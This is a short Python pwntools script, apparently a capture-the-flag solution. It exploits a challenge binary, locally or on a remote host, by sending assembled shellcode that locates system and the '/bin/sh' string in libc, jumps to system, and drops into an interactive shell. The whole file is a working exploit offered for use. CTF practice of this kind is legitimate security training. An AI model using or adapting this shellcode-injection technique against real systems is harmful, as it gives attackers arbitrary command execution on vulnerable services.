from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return process(_path)

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    libc.address = 0
    payload = asm(f'''
                mov rbp, fs:[8]
                mov rsp, rbp
                sub rsp, 0x18
                mov rax, rbp
                add rax, 0x1ea0
                mov rdi, rax
                add rdi, {next(libc.search(b'/bin/sh'))}
                add rax, {libc.sym['system']}
                jmp rax
                ''')
    print(payload)
    _sendline(b'(max: 100):', payload)

    check()

if __name__ == "__main__":
    main()
